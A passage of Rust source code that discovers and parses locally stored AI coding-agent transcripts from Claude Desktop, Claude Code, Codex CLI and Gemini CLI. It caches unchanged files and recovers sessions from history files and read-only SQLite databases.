                    .with_context(|| format!("Failed reading {src:?} transcript {path:?}"))?;
                let gemini = if src == ExternalAgentSource::GeminiCli {
                    parse_gemini_cli_jsonl_str(path, &raw, gemini_projects, true)
                        .ok()
                        .flatten()
                } else {
                    None
                };
                match gemini {
                    Some(sess) => Some(sess),
                    None => {
                        parse_generic_agent_jsonl_str(path, &raw, src, default_folder_for(src))?
                    }
                }
            }
            TranscriptParser::CoworkAudit => {
                let turns = parse_claude_cowork_audit_jsonl(path)
                    .with_context(|| format!("no conversation in {path:?}"))?;
                Some(ImportedAgentSession {
                    source: ExternalAgentSource::ClaudeApp,
                    external_session_id: String::new(),
                    folder: String::new(),
                    working_dir: None,
                    title: turns
                        .iter()
                        .find(|t| t.role == "user")
                        .map(|t| title_from_text(&t.content))
                        .unwrap_or_else(|| "Claude Desktop session".to_string()),
                    resume_cmd: None,
                    subagent_count: 0,
                    touched_files: Vec::new(),
                    turns,
                    transcript_path: path.to_string_lossy().to_string(),
                    bad_lines: 0,
                })
            }
        };
        Ok(parsed.map(|mut sess| {
            if let Some(model) = &self.fallback_model {
                for turn in &mut sess.turns {
                    if turn.role == "assistant" && turn.model_hint.is_none() {
                        turn.model_hint = Some(model.clone());
                    }
                }
            }
            sess.fill_missing_timestamps(self.fallback_time.as_deref());
            sess
        }))
    }
}

/// What is remembered of a transcript that was read before.
struct KnownTranscript {
    stamp: FileStamp,
    /// The session without its turns and touched files; `None`: no conversation in the file.
    session: Option<ImportedAgentSession>,
    stored: Option<StoredAs>,
}

/// How a session was last stored. Titles and directories can also come from other files (the
/// Codex database), so they are compared on their own.
#[derive(Clone)]
struct StoredAs {
    mark: Option<u64>,
    title: String,
    folder: String,
    working_dir: Option<String>,
}

/// Transcripts read by this process. Heavy users have gigabytes of them and a scan runs every
/// minute or two, so an unchanged file must not be read again.
fn known_transcripts() -> std::sync::MutexGuard<'static, HashMap<PathBuf, KnownTranscript>> {
    static KNOWN: std::sync::OnceLock<std::sync::Mutex<HashMap<PathBuf, KnownTranscript>>> =
        std::sync::OnceLock::new();
    KNOWN
        .get_or_init(Default::default)
        .lock()
        .unwrap_or_else(|e| e.into_inner())
}

/// Makes the next scan read every transcript again; with `sources`, only those of these agents.
pub fn forget_known_transcripts(sources: Option<&[&str]>) {
    known_transcripts().retain(|_, known| match (sources, &known.session) {
        (Some(sources), Some(sess)) => !sources.contains(&sess.source.as_str()),
        (Some(_), None) => true,
        (None, _) => false,
    });
}

/// One conversation found by [`discover_local_sessions_incrementally`]. For a transcript that did
/// not change since an earlier scan, everything but the messages is known without reading it.
pub struct FoundSession {
    session: ImportedAgentSession,
    file: Option<TranscriptFile>,
    unread: bool,
    stored: Option<StoredAs>,
}

/// Confirms that a session read from a transcript was stored.
pub struct ImportReceipt {
    path: PathBuf,
    stamp: FileStamp,
    title: String,
    folder: String,
    working_dir: Option<String>,
}

impl From<ImportedAgentSession> for FoundSession {
    fn from(session: ImportedAgentSession) -> Self {
        Self {
            session,
            file: None,
            unread: false,
            stored: None,
        }
    }
}

impl std::ops::Deref for FoundSession {
    type Target = ImportedAgentSession;
    fn deref(&self) -> &ImportedAgentSession {
        &self.session
    }
}

impl std::ops::DerefMut for FoundSession {
    fn deref_mut(&mut self) -> &mut ImportedAgentSession {
        &mut self.session
    }
}

impl FoundSession {
    /// The messages were not read: they must never be stored as they are (there are none).
    pub fn is_unread(&self) -> bool {
        self.unread
    }

    /// The mark given to [`ImportReceipt::stored`], when nothing changed since then.
    pub fn stored_mark(&self) -> Option<u64> {
        self.stored
            .as_ref()
            .filter(|s| {
                s.title == self.session.title
                    && s.folder == self.session.folder
                    && s.working_dir == self.session.working_dir
            })
            .and_then(|s| s.mark)
    }

    /// The whole conversation, read now if it was not yet. `None`: its file is gone or empty.
    pub fn into_session(self) -> Option<(ImportedAgentSession, Option<ImportReceipt>)> {
        let Self {
            mut session,
            file,
            unread,
            ..
        } = self;
        if unread {
            let full = file.as_ref()?.read(None).ok().flatten()?;
            session.turns = full.turns;
            session.touched_files = full.touched_files;
        }
        let receipt = file.and_then(|f| {
            Some(ImportReceipt {
                path: f.path,
                stamp: f.stamp?,
                title: session.title.clone(),
                folder: session.folder.clone(),
                working_dir: session.working_dir.clone(),
            })
        });
        Some((session, receipt))
    }
}

impl ImportReceipt {
    /// Call only after the session is in the store; `mark` identifies what was stored there.
    pub fn stored(self, mark: Option<u64>) {
        if let Some(known) = known_transcripts().get_mut(&self.path) {
            // Another scan may have read a newer version meanwhile.
            if known.stamp == self.stamp {
                known.stored = Some(StoredAs {
                    mark,
                    title: self.title,
                    folder: self.folder,
                    working_dir: self.working_dir,
                });
            }
        }
    }
}

/// What an earlier scan learned from `file`: `None` when it has to be read, `Some(None)` when it
/// holds no conversation.
fn recall_transcript(file: &TranscriptFile) -> Option<Option<FoundSession>> {
    let map = known_transcripts();
    let known = map.get(&file.path)?;
    if file.stamp.as_ref() != Some(&known.stamp) {
        return None;
    }
    Some(known.session.as_ref().map(|session| FoundSession {
        session: session.clone(),
        file: Some(file.clone()),
        unread: true,
        stored: known.stored.clone(),
    }))
}

fn remember_transcript(file: &TranscriptFile, session: Option<&ImportedAgentSession>) {
    let Some(stamp) = file.stamp.clone() else {
        return;
    };
    let session = session.map(|s| ImportedAgentSession {
        source: s.source,
        external_session_id: s.external_session_id.clone(),
        folder: s.folder.clone(),
        working_dir: s.working_dir.clone(),
        title: s.title.clone(),
        resume_cmd: s.resume_cmd.clone(),
        subagent_count: s.subagent_count,
        touched_files: Vec::new(),
        turns: Vec::new(),
        transcript_path: s.transcript_path.clone(),
        bad_lines: s.bad_lines,
    });
    known_transcripts().insert(
        file.path.clone(),
        KnownTranscript {
            stamp,
            session,
            stored: None,
        },
    );
}

/// The conversation in a JSONL transcript; with `incremental`, an unchanged file is not read.
fn find_in_transcript(
    path: PathBuf,
    source: ExternalAgentSource,
    gemini_projects: Option<&HashMap<String, String>>,
    incremental: bool,
) -> Option<FoundSession> {
    let context = match source {
        _ if !incremental => String::new(),
        ExternalAgentSource::ClaudeCode => claude_subagent_files(&path).to_string(),
        ExternalAgentSource::GeminiCli => {
            format!(
                "{:?}",
                resolve_gemini_project_context(&path, gemini_projects)
            )
        }
        _ => String::new(),
    };
    let file = TranscriptFile::new(path, TranscriptParser::Jsonl(source), context);
    if incremental {
        if let Some(known) = recall_transcript(&file) {
            return known;
        }
    }
    // A file that could not be read (in use, too large) is not remembered as empty.
    let parsed = file.read(gemini_projects).ok()?;
    if incremental {
        remember_transcript(&file, parsed.as_ref());
    }
    parsed.map(|session| FoundSession {
        session,
        file: Some(file),
        unread: false,
        stored: None,
    })
}

fn default_folder_for(source: ExternalAgentSource) -> &'static str {
    match source {
        ExternalAgentSource::Antigravity => "antigravity-workspace",
        ExternalAgentSource::CodexCli => "codex-workspace",
        ExternalAgentSource::GeminiCli => "gemini-workspace",
        ExternalAgentSource::CursorIde => "cursor-workspace",
        _ => "imported-workspace",
    }
}

/// Scans a directory root for `.jsonl` transcripts from Claude Code, Codex CLI, Gemini CLI, or Antigravity.
pub fn scan_external_transcript_directory(
    root: &Path,
    source_hint: ExternalAgentSource,
) -> Vec<ImportedAgentSession> {
    scan_external_transcript_directory_with_report(root, source_hint, max_files_per_root()).0
}

/// Like [`scan_external_transcript_directory`] with an explicit file limit and a report. Sub-agent
/// files are filtered out FIRST, then the files are sorted by modification time (newest first) and
/// only then is the limit applied, so the most recent conversations are never the ones dropped.
pub fn scan_external_transcript_directory_with_report(
    root: &Path,
    source_hint: ExternalAgentSource,
    max_files: usize,
) -> (Vec<ImportedAgentSession>, ScanReport) {
    let (found, report) = scan_transcript_directory(root, source_hint, max_files, false);
    (found.into_iter().map(|f| f.session).collect(), report)
}

fn scan_transcript_directory(
    root: &Path,
    source_hint: ExternalAgentSource,
    max_files: usize,
    incremental: bool,
) -> (Vec<FoundSession>, ScanReport) {
    let mut report = ScanReport::default();
    let mut all = Vec::new();
    collect_jsonl_files(root, 0, 5, &mut all);

    let mut files: Vec<(PathBuf, std::time::SystemTime)> = Vec::new();
    for file in all {
        let is_subagent = file
            .components()
            .any(|c| c.as_os_str().to_str() == Some("subagents"));
        let is_full_dump = file
            .file_name()
            .and_then(|s| s.to_str())
            .map(|n| n == "transcript_full.jsonl")
            .unwrap_or(false);
        if is_subagent || is_full_dump {
            report.skipped_subagent_files += 1;
            continue;
        }
        let mtime = file_mtime(&file);
        files.push((file, mtime));
    }
    sort_newest_first(&mut files);
    if files.len() > max_files {
        report.truncated_by_limit = files.len() - max_files;
        files.truncate(max_files);
    }
    report.scanned_files = files.len();

    let gemini_projects_map = if source_hint == ExternalAgentSource::GeminiCli {
        root.parent().map(load_gemini_projects_map)
    } else {
        None
    };

    let mut sessions = Vec::new();
    for (file, _) in files {
        match find_in_transcript(file, source_hint, gemini_projects_map.as_ref(), incremental) {
            Some(found) => {
                report.bad_lines += found.bad_lines;
                sessions.push(found);
            }
            None => report.unreadable_or_empty_files += 1,
        }
    }
    (sessions, report)
}

fn collect_json_chat_files(dir: &Path, depth: usize, max_depth: usize, out: &mut Vec<PathBuf>) {
    if depth > max_depth || !dir.exists() {
        return;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in entries.filter_map(|e| e.ok()) {
        let p = entry.path();
        if p.is_dir() {
            collect_json_chat_files(&p, depth + 1, max_depth, out);
        } else if p.extension().and_then(|x| x.to_str()) == Some("json") {
            if let Some(name) = p.file_name().and_then(|s| s.to_str()) {
                if name.starts_with("session-") || name.contains("chat") {
                    out.push(p);
                }
            }
        }
    }
}

fn push_unique_dir(out: &mut Vec<PathBuf>, candidate: PathBuf) {
    if !candidate.as_os_str().is_empty() && !out.contains(&candidate) {
        out.push(candidate);
    }
}

/// Discovers primary user home plus cross-mounted Windows user profiles when running inside WSL
/// (`/mnt/c/Users/<Name>`), skipping system/template accounts.
fn candidate_user_homes(primary_home: &Path) -> Vec<PathBuf> {
    let mut homes = vec![primary_home.to_path_buf()];
    let wsl_users = Path::new("/mnt/c/Users");
    if wsl_users.is_dir() {
        if let Ok(entries) = std::fs::read_dir(wsl_users) {
            for e in entries.filter_map(|e| e.ok()) {
                let p = e.path();
                if !p.is_dir() {
                    continue;
                }
                let Some(name) = p.file_name().and_then(|s| s.to_str()) else {
                    continue;
                };
                if matches!(
                    name,
                    "Public" | "Default" | "Default User" | "All Users" | "WDAGUtilityAccount"
                ) || name.starts_with('.')
                {
                    continue;
                }
                push_unique_dir(&mut homes, p);
            }
        }
    }
    homes
}

fn candidate_roaming_appdatas(homes: &[PathBuf]) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Some(a) = std::env::var_os("APPDATA").map(PathBuf::from) {
        push_unique_dir(&mut out, a);
    }
    if let Some(x) = std::env::var_os("XDG_CONFIG_HOME").map(PathBuf::from) {
        push_unique_dir(&mut out, x);
    }
    for h in homes {
        push_unique_dir(&mut out, h.join("AppData/Roaming"));
        push_unique_dir(&mut out, h.join("Library/Application Support"));
        push_unique_dir(&mut out, h.join(".config"));
    }
    out
}

fn candidate_local_appdatas(homes: &[PathBuf]) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Some(l) = std::env::var_os("LOCALAPPDATA").map(PathBuf::from) {
        push_unique_dir(&mut out, l);
    }
    if let Some(x) = std::env::var_os("XDG_DATA_HOME").map(PathBuf::from) {
        push_unique_dir(&mut out, x);
    }
    for h in homes {
        push_unique_dir(&mut out, h.join("AppData/Local"));
        push_unique_dir(&mut out, h.join("Library/Application Support"));
        push_unique_dir(&mut out, h.join(".local/share"));
    }
    out
}

/// Expands Windows Store MSIX packaged app roots matching `<LocalAppData>/Packages/<prefix>_*/LocalCache/Roaming/<subpath>`
/// as well as Claude's newer MSIX `<LocalAppData>/Claude-Data/claude_*` container.
fn expand_msix_roaming_roots(
    local_appdatas: &[PathBuf],
    pkg_prefix: &str,
    subpath: &str,
) -> Vec<PathBuf> {
    let mut out = Vec::new();
    for local in local_appdatas {
        let pkgs = local.join("Packages");
        if let Ok(entries) = std::fs::read_dir(&pkgs) {
            for e in entries.filter_map(|e| e.ok()) {
                let p = e.path();
                if !p.is_dir() {
                    continue;
                }
                if let Some(name) = p.file_name().and_then(|s| s.to_str()) {
                    if name.starts_with(pkg_prefix) {
                        let roaming = p.join("LocalCache/Roaming").join(subpath);
                        if roaming.exists() {
                            push_unique_dir(&mut out, roaming);
                        }
                        let local_cache = p.join("LocalCache/Local").join(subpath);
                        if local_cache.exists() {
                            push_unique_dir(&mut out, local_cache);
                        }
                    }
                }
            }
        }
        if pkg_prefix == "Claude_" {
            let claude_data = local.join("Claude-Data");
            if let Ok(entries) = std::fs::read_dir(&claude_data) {
                for e in entries.filter_map(|e| e.ok()) {
                    let p = e.path();
                    if p.is_dir() {
                        push_unique_dir(&mut out, p);
                    }
                }
            }
        }
    }
    out
}

fn epoch_to_rfc3339(val: &Value) -> Option<String> {
    if let Some(s) = val.as_str() {
        return normalize_timestamp(s).or_else(|| Some(s.to_string()));
    }
    let n = val.as_i64().or_else(|| val.as_f64().map(|f| f as i64))?;
    // Distinguish milliseconds (> 10^11) from seconds
    let (secs, nsecs) = if n > 100_000_000_000 {
        (n / 1000, ((n % 1000).unsigned_abs() as u32) * 1_000_000)
    } else if n > 0 {
        (n, 0)
    } else {
        return None;
    };
    chrono::DateTime::<chrono::Utc>::from_timestamp(secs, nsecs).map(|d| d.to_rfc3339())
}

fn collect_claude_desktop_manifests(
    dir: &Path,
    depth: usize,
    max_depth: usize,
    out: &mut Vec<PathBuf>,
) {
    if depth > max_depth || !dir.is_dir() {
        return;
    }
    let Ok(entries) = std::fs::read_dir(dir) else {
        return;
    };
    for e in entries.filter_map(|e| e.ok()) {
        let p = e.path();
        if p.is_dir() {
            let name = p.file_name().and_then(|s| s.to_str()).unwrap_or("");
            // Do not recurse into `<session>/uploads`, `outputs`, `.claude`, or `subagents` when hunting manifests
            if matches!(
                name,
                ".claude" | "uploads" | "outputs" | "subagents" | "node_modules"
            ) || name.starts_with("local_")
            {
                continue;
            }
            collect_claude_desktop_manifests(&p, depth + 1, max_depth, out);
        } else if p.extension().and_then(|x| x.to_str()) == Some("json") {
            if let Some(fname) = p.file_name().and_then(|s| s.to_str()) {
                if fname.starts_with("local_") {
                    out.push(p);
                }
            }
        }
    }
}

/// Parses a Claude Desktop Cowork `audit.jsonl` fallback log when `.claude/projects/*.jsonl` is absent.
fn parse_claude_cowork_audit_jsonl(path: &Path) -> Option<Vec<ImportedTurn>> {
    let raw = read_transcript_lossy(path).ok()?;
    if let Ok(Some(sess)) = parse_claude_code_jsonl_str(path, &raw, false) {
        if !sess.turns.is_empty() {
            return Some(sess.turns);
        }
    }
    let mut turns = Vec::new();
    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(v) = serde_json::from_str::<Value>(line) else {
            continue;
        };
        let role_raw = v
            .get("role")
            .or_else(|| v.get("type"))
            .or_else(|| v.get("actor"))
            .or_else(|| v.get("event"))
            .and_then(Value::as_str)
            .unwrap_or("");
        let role = match role_raw {
            "user" | "human" | "user_message" | "prompt" => "user",
            "assistant" | "agent" | "assistant_message" | "response" => "assistant",
            _ => continue,
        };
        let txt = raw_message_text(&v);
        let txt = if txt.trim().is_empty() {
            v.get("message")
                .and_then(|m| {
                    m.as_str()
                        .map(ToString::to_string)
                        .or_else(|| Some(raw_message_text(m)))
                })
                .unwrap_or_default()
        } else {
            txt
        };
        let cleaned = txt.trim();
        if cleaned.is_empty() || is_claude_plumbing(cleaned) {
            continue;
        }
        turns.push(ImportedTurn {
            role: role.to_string(),
            content: redact_sensitive_text(cleaned),
            model_hint: v
                .get("model")
                .and_then(Value::as_str)
                .map(ToString::to_string),
            tool_actions: Vec::new(),
            timestamp: v
                .get("timestamp")
                .or_else(|| v.get("createdAt"))
                .and_then(epoch_to_rfc3339),
            key: v
                .get("uuid")
                .or_else(|| v.get("id"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(|id| format!("cda:{id}")),
        });
    }
    (!turns.is_empty()).then_some(turns)
}

/// Discovers Claude Desktop sessions from `claude-code-sessions` (Code tab) and
/// `local-agent-mode-sessions` (Cowork tab) without requiring any ZIP/JSON export.
pub fn discover_claude_desktop_sessions(
    claude_app_root: &Path,
    max_files: usize,
) -> (Vec<ImportedAgentSession>, ScanReport) {
    let (found, report) = scan_claude_desktop(claude_app_root, max_files, false);
    (found.into_iter().map(|f| f.session).collect(), report)
}

fn scan_claude_desktop(
    claude_app_root: &Path,
    max_files: usize,
    incremental: bool,
) -> (Vec<FoundSession>, ScanReport) {
    let mut sessions = Vec::new();
    let mut report = ScanReport::default();

    for tab_dir_name in ["claude-code-sessions", "local-agent-mode-sessions"] {
        let tab_root = claude_app_root.join(tab_dir_name);
        if !tab_root.is_dir() {
            continue;
        }
        let is_cowork = tab_dir_name == "local-agent-mode-sessions";
        let mut manifests = Vec::new();
        collect_claude_desktop_manifests(&tab_root, 0, 4, &mut manifests);
        let mut timed: Vec<(PathBuf, std::time::SystemTime)> = manifests
            .into_iter()
            .map(|p| {
                let m = file_mtime(&p);
                (p, m)
            })
            .collect();
        sort_newest_first(&mut timed);
        if timed.len() > max_files {
            report.truncated_by_limit += timed.len() - max_files;
            timed.truncate(max_files);
        }

        let mut tab_count = 0usize;
        for (manifest_path, mtime) in timed {
            report.scanned_files += 1;
            let Some(parent) = manifest_path.parent() else {
                continue;
            };
            let stem = manifest_path
                .file_stem()
                .and_then(|s| s.to_str())
                .unwrap_or("");
            let bare_id = stem.strip_prefix("local_").unwrap_or(stem);

            // Respect Claude Desktop deletion tombstones (`deleted_<id>` or `deleted_local_<id>`)
            if parent.join(format!("deleted_{bare_id}")).exists()
                || parent.join(format!("deleted_{stem}")).exists()
                || parent.join(format!("deleted_{bare_id}.json")).exists()
            {
                continue;
            }

            let Ok(raw_manifest) = read_transcript_lossy(&manifest_path) else {
                report.unreadable_or_empty_files += 1;
                continue;
            };
            // Guard against null-byte (`0x00`) corrupted manifests left by force-quit / crash mid-flush
            let trimmed_manifest =
                raw_manifest.trim_matches(|c: char| c.is_whitespace() || c == '\0');
            if trimmed_manifest.is_empty() {
                report.unreadable_or_empty_files += 1;
                continue;
            }
            let Ok(meta) = serde_json::from_str::<Value>(trimmed_manifest) else {
                report.unreadable_or_empty_files += 1;
                continue;
            };

            let session_id = meta
                .get("sessionId")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .unwrap_or(stem)
                .to_string();
            let cli_sid = meta
                .get("cliSessionId")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(ToString::to_string);
            let manifest_title = ["title", "name", "summary"]
                .iter()
                .find_map(|k| meta.get(*k).and_then(Value::as_str))
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(|s| s.chars().take(80).collect::<String>());
            let manifest_cwd = meta
                .get("cwd")
                .or_else(|| meta.get("projectPath"))
                .or_else(|| meta.get("workingDirectory"))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(ToString::to_string)
                .or_else(|| {
                    meta.get("userSelectedFolders")
                        .and_then(Value::as_array)
                        .and_then(|a| a.first())
                        .and_then(Value::as_str)
                        .filter(|s| !s.is_empty())
                        .map(ToString::to_string)
                });
            let manifest_model = meta
                .get("model")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
                .map(ToString::to_string);
            let manifest_ts = meta
                .get("lastActivityAt")
                .or_else(|| meta.get("updatedAt"))
                .or_else(|| meta.get("createdAt"))
                .and_then(epoch_to_rfc3339)
                .or_else(|| mtime_rfc3339(mtime));

            // Candidate sibling directories holding `.claude/projects/*/*.jsonl` or `audit.jsonl`
            let mut candidate_dirs = vec![parent.join(&session_id), parent.join(stem)];
            if !bare_id.is_empty() {
                candidate_dirs.push(parent.join(bare_id));
            }
            if let Some(ref c_id) = cli_sid {
                candidate_dirs.push(parent.join(c_id));
            }

            // The manifest shapes the session too: a changed one counts as a changed transcript.
            let manifest_stamp = format!(
                "{mtime:?} {}",
                hex::encode(sha2::Sha256::digest(trimmed_manifest.as_bytes()))
            );
            let transcript = |path: PathBuf, parser: TranscriptParser| {
                let context = format!("{} {manifest_stamp}", claude_subagent_files(&path));
                let mut file = TranscriptFile::new(path, parser, context);
                file.fallback_time = manifest_ts.clone();
                file.fallback_model = manifest_model.clone();
                file
            };
            // `None`: no conversation there.
            let load = |file: TranscriptFile| -> Option<FoundSession> {
                if incremental {
                    if let Some(known) = recall_transcript(&file) {
                        return known;
                    }
                }
                let parsed = file.read(None).ok()?;
                if incremental && parsed.is_none() {
                    remember_transcript(&file, None);
                }
                parsed.map(|session| FoundSession {
                    session,
                    file: Some(file),
                    unread: false,
                    stored: None,
                })
            };

            let mut loaded_session: Option<FoundSession> = None;
            for sdir in candidate_dirs {
                if !sdir.is_dir() {
                    continue;
                }
                let nested_projects = sdir.join(".claude").join("projects");
                if nested_projects.is_dir() {
                    let mut jsonls = Vec::new();
                    collect_jsonl_files(&nested_projects, 0, 3, &mut jsonls);
                    jsonls.retain(|p| {
                        !p.components()
                            .any(|c| c.as_os_str().to_str() == Some("subagents"))
                    });
                    if let Some(best_jsonl) = jsonls.into_iter().max_by_key(|p| file_mtime(p)) {
                        let parser = TranscriptParser::Jsonl(ExternalAgentSource::ClaudeCode);
                        loaded_session = load(transcript(best_jsonl, parser));
                        if loaded_session.is_some() {
                            break;
                        }
                    }
                }
                let audit = sdir.join("audit.jsonl");
                if audit.is_file() {
                    if let Some(mut found) = load(transcript(audit, TranscriptParser::CoworkAudit))
                    {
                        found.external_session_id =
                            cli_sid.clone().unwrap_or_else(|| session_id.clone());
                        found.folder = manifest_cwd
                            .as_deref()
                            .and_then(last_path_segment)
                            .unwrap_or_else(|| {
                                if is_cowork {
                                    "Claude Desktop (Cowork)".to_string()
                                } else {
                                    "Claude Desktop".to_string()
                                }
                            });
                        found.working_dir = manifest_cwd.clone();
                        loaded_session = Some(found);
                        break;
                    }
                }
            }

            if let Some(mut sess) = loaded_session {
                sess.source = ExternalAgentSource::ClaudeApp;
                if let Some(t) = manifest_title {
                    sess.title = t;
                }
                if sess.working_dir.is_none() {
                    if let Some(ref cwd) = manifest_cwd {
                        sess.working_dir = Some(cwd.clone());
                        if let Some(seg) = last_path_segment(cwd) {
                            sess.folder = seg;
                        }
                    }
                }
                if let Some(ref c_id) = cli_sid {
                    if is_safe_resume_id(c_id) {
                        sess.resume_cmd = Some(format!("claude --resume {c_id}"));
                    }
                }
                if let Some(file) = sess.file.as_ref().filter(|_| incremental && !sess.unread) {
                    remember_transcript(file, Some(&sess.session));
                }
                report.bad_lines += sess.bad_lines;
                sessions.push(sess);
                tab_count += 1;
            } else {
                report.unreadable_or_empty_files += 1;
            }
        }
        report.note_source(ExternalAgentSource::ClaudeApp, &tab_root, true, tab_count);
    }

    (sessions, report)
}

/// Fallback recovery from `~/.claude/history.jsonl` for Claude Code sessions whose `projects/`
/// transcript expired past `cleanupPeriodDays` (30 days default).
fn parse_claude_history_jsonl_fallback(
    history_file: &Path,
    existing_ids: &HashSet<String>,
) -> Vec<ImportedAgentSession> {
    let Ok(raw) = read_transcript_lossy(history_file) else {
        return Vec::new();
    };
    let mut grouped: Vec<(String, Option<String>, Vec<ImportedTurn>)> = Vec::new();
    let mut index_by_sid: HashMap<String, usize> = HashMap::new();

    for line in raw.lines().filter(|l| !l.trim().is_empty()) {
        let Ok(v) = serde_json::from_str::<Value>(line) else {
            continue;
        };
        let Some(sid) = v
            .get("sessionId")
            .or_else(|| v.get("session_id"))
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        else {
            continue;
        };
        if existing_ids.contains(sid) {
            continue;
        }
        let Some(display) = v
            .get("display")
            .or_else(|| v.get("prompt"))
            .or_else(|| v.get("text"))
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|s| !s.is_empty() && !s.starts_with('/') && !is_claude_plumbing(s))
        else {
            continue;
        };
        let proj = v
            .get("project")
            .or_else(|| v.get("cwd"))
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
            .map(ToString::to_string);
        let ts = v.get("timestamp").and_then(epoch_to_rfc3339);
        let idx = *index_by_sid.entry(sid.to_string()).or_insert_with(|| {
            let i = grouped.len();
            grouped.push((sid.to_string(), proj.clone(), Vec::new()));
            i
        });
        if grouped[idx].1.is_none() && proj.is_some() {
            grouped[idx].1 = proj;
        }
        grouped[idx].2.push(ImportedTurn {
            role: "user".to_string(),
            content: redact_sensitive_text(display),
            model_hint: None,
            tool_actions: Vec::new(),
            timestamp: ts,
            key: None,
        });
    }

    grouped
        .into_iter()
        .filter(|(_, _, turns)| !turns.is_empty())
        .map(|(sid, proj, turns)| {
            let folder = proj
                .as_deref()
                .and_then(last_path_segment)
                .unwrap_or_else(|| "claude-history".to_string());
            let title = title_from_text(&turns[0].content);
            ImportedAgentSession {
                source: ExternalAgentSource::ClaudeCode,
                resume_cmd: is_safe_resume_id(&sid).then(|| format!("claude --resume {sid}")),
                external_session_id: sid,
                folder,
                working_dir: proj,
                title: if title.is_empty() {
                    "Claude Code session".to_string()
                } else {
                    title
                },
                subagent_count: 0,
                touched_files: Vec::new(),
                turns,
                transcript_path: history_file.to_string_lossy().to_string(),
                bad_lines: 0,
            }
        })
        .collect()
}

fn sqlite_has_table(conn: &rusqlite::Connection, table: &str) -> bool {
    conn.query_row(
        "SELECT 1 FROM sqlite_master WHERE type = 'table' AND name = ?1 LIMIT 1",
        [table],
        |_| Ok(()),
    )
    .is_ok()
}

fn sqlite_table_columns(conn: &rusqlite::Connection, table: &str) -> HashSet<String> {
    if !table.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
        return HashSet::new();
    }
    let sql = format!("PRAGMA table_info({table})");
    let Ok(mut stmt) = conn.prepare(&sql) else {
        return HashSet::new();
    };
    let Ok(rows) = stmt.query_map([], |r| r.get::<_, String>(1)) else {
        return HashSet::new();
    };
    rows.filter_map(|r| r.ok()).collect()
}

/// Enriches discovered Codex sessions with thread titles/cwds from `~/.codex/state_*.sqlite` /
/// `thread_history_*.sqlite` (read-only) and recovers any threads whose rollout file moved or was
/// recorded only in SQLite / `history.jsonl`.
fn discover_codex_sqlite_and_history_fallback(
    codex_base: &Path,
    discovered: &mut Vec<FoundSession>,
    report: &mut ScanReport,
    incremental: bool,
) {
    let mut existing_ids: HashSet<String> = discovered
        .iter()
        .filter(|s| s.source == ExternalAgentSource::CodexCli)
        .map(|s| s.external_session_id.clone())
        .collect();

    for db_name in ["state_5.sqlite", "state.sqlite", "thread_history_1.sqlite"] {
        let db_path = codex_base.join(db_name);
        if !db_path.is_file() {
            continue;
        }
        let Ok(conn) = rusqlite::Connection::open_with_flags(
            &db_path,
            rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
        ) else {
            continue;
        };

        if sqlite_has_table(&conn, "threads") {
            let cols = sqlite_table_columns(&conn, "threads");
            if cols.contains("id") {
                let title_expr = if cols.contains("title") {
                    "title"
                } else {
                    "NULL"
                };
                let cwd_expr = if cols.contains("cwd") { "cwd" } else { "NULL" };
                let rollout_expr = if cols.contains("rollout_path") {
                    "rollout_path"
                } else {
                    "NULL"
                };
                let sql = format!(
                    "SELECT id, {title_expr}, {cwd_expr}, {rollout_expr} FROM threads LIMIT 500"
                );
                if let Ok(mut stmt) = conn.prepare(&sql) {
                    if let Ok(rows) = stmt.query_map([], |r| {
                        Ok((
                            r.get::<_, String>(0)?,
                            r.get::<_, Option<String>>(1).ok().flatten(),
                            r.get::<_, Option<String>>(2).ok().flatten(),
                            r.get::<_, Option<String>>(3).ok().flatten(),
                        ))
                    }) {
                        for (tid, t_title, t_cwd, rollout_opt) in rows.filter_map(|r| r.ok()) {
                            if let Some(existing) = discovered.iter_mut().find(|s| {
                                s.source == ExternalAgentSource::CodexCli
                                    && s.external_session_id == tid
                            }) {
                                if let Some(t) =
                                    t_title.as_deref().map(str::trim).filter(|s| !s.is_empty())
                                {
                                    existing.title = t.chars().take(80).collect();
                                }
                                if existing.working_dir.is_none() {
                                    if let Some(c) =
                                        t_cwd.as_deref().map(str::trim).filter(|s| !s.is_empty())
                                    {
                                        existing.working_dir = Some(c.to_string());
                                        if let Some(seg) = last_path_segment(c) {
                                            existing.folder = seg;
                                        }
                                    }
                                }
                            } else if let Some(rp) = rollout_opt {
                                let p = PathBuf::from(&rp);
                                if p.is_file() {
                                    if let Some(mut sess) = find_in_transcript(
                                        p,
                                        ExternalAgentSource::CodexCli,
                                        None,
                                        incremental,
                                    ) {
                                        if let Some(t) = t_title
                                            .as_deref()
                                            .map(str::trim)
                                            .filter(|s| !s.is_empty())
                                        {
                                            sess.title = t.chars().take(80).collect();
                                        }
                                        existing_ids.insert(sess.external_session_id.clone());
                                        report.note_source(
                                            ExternalAgentSource::CodexCli,
                                            &db_path,
                                            true,
                                            1,
                                        );
                                        discovered.push(sess);
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    let hist = codex_base.join("history.jsonl");
    if hist.is_file() {
        if let Ok(raw) = read_transcript_lossy(&hist) {
            let mut grouped: Vec<(String, Vec<ImportedTurn>)> = Vec::new();
            let mut idx_map: HashMap<String, usize> = HashMap::new();
            for line in raw.lines().filter(|l| !l.trim().is_empty()) {
                let Ok(v) = serde_json::from_str::<Value>(line) else {
                    continue;
                };
                let Some(sid) = v
                    .get("session_id")
                    .or_else(|| v.get("sessionId"))
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                else {
                    continue;
                };
                if existing_ids.contains(sid) {
                    continue;
                }
                let Some(txt) = v
                    .get("text")
                    .or_else(|| v.get("prompt"))
                    .and_then(Value::as_str)
